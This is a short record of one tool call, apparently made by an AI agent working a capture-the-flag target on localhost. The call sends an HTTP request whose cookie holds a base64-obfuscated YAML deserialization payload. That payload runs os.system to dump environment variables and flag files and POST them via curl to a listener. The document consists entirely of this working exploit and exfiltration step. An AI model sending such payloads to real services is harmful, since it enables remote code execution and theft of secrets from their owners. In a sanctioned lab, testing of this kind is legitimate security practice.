# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若监听器收到env/flag数据则读/tmp/ssrfhit.log提取flag；无数据则改用其他回显通道","directly_call_identifier":"inject_yaml_exfil_env","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: bookmarks=ISFweXRob24vb2JqZWN0L2FwcGx5Om9zLnN5c3RlbSBbIihlbnY7IGNhdCAvZmxhZyogL2ZsYWcudHh0IDI+L2Rldi9udWxsKSB8IGN1cmwgLXMgLVggUE9TVCAtLWRhdGEtYmluYXJ5IEAtIGh0dHA6Ly8xMjcuMC4wLjE6NTc2MzEvZXhmaWwiXQo=\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36","https":"auto","method":"GET","redirect-times":0,"regexp-match":"(?i)error|exception|flag|secret|env","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32864/list"},"next_movements":[{"id":"exfil_env_via_listener","op":"doing"},{"id":"inject_yaml_deser_probe","op":"done"}]}
```

